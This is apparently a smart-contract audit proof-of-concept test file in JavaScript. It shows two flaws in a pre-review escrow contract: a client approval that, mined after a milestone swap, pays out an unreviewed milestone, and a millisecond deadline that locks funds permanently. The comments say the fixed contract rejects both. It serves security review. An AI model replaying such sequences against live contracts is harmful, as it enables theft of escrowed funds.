// Proof of concept for findings F-01 and F-02. Runs against MilestoneEscrow_before_review.sol.txt only:
// the fixed contract rejects both sequences (regression tests are in tests/MilestoneEscrow.test.js).
const { expect } = require("chai");
const { ethers } = require("hardhat");
const { time } = require("@nomicfoundation/hardhat-network-helpers");

const DAY = 86400;
describe("Proof of concept - contract before review", () => {
  it("F-01: an approval meant for milestone 0 pays milestone 1, which the client never saw", async () => {
    const [owner, client, freelancer, arbiter] = await ethers.getSigners();
    const escrow = await ethers.deployContract("MilestoneEscrow", [owner.address]);
    const deadline = (await time.latest()) + 60 * DAY;
    await escrow.connect(client).createJob(freelancer, arbiter, [1n, 100n], deadline, DAY, { value: 101n });
    await escrow.connect(freelancer).acceptJob(0);
    await escrow.connect(freelancer).submitMilestone(0, ethers.id("real work"));
    await time.increase(DAY + 1);

    // The client signs "approve" while milestone 0 is the one on screen, but the transaction is mined
    // after the freelancer has claimed milestone 0 and submitted an empty milestone 1.
    const signedWhileLookingAtMilestone0 = await escrow.approveMilestone.populateTransaction(0);
    await escrow.connect(freelancer).claimAfterTimeout(0);
    await escrow.connect(freelancer).submitMilestone(0, ethers.id("junk"));
    await client.sendTransaction(signedWhileLookingAtMilestone0);

    expect(await escrow.pendingWithdrawals(freelancer)).to.equal(101n);
    console.log("      freelancer credited 101 wei; client reviewed only the 1 wei milestone");
  });

  it("F-02: a far-future deadline makes an abandoned job unrecoverable for the client", async () => {
    const [owner, client, freelancer, arbiter] = await ethers.getSigners();
    const escrow = await ethers.deployContract("MilestoneEscrow", [owner.address]);
    // A typical mistake: milliseconds instead of seconds.
    const deadline = BigInt(await time.latest()) * 1000n;
    await escrow.connect(client).createJob(freelancer, arbiter, [100n], deadline, DAY, { value: 100n });
    await escrow.connect(freelancer).acceptJob(0);
    await time.increase(100 * 365 * DAY); // freelancer disappears for 100 years
    await expect(escrow.connect(client).reclaimAfterDeadline(0)).to.be.revertedWithCustomError(escrow, "DeadlineNotPassed");
    await expect(escrow.connect(client).cancelJob(0)).to.be.revertedWithCustomError(escrow, "InvalidState");
    console.log("      after 100 years the client still cannot recover the 100 wei");
  });
});
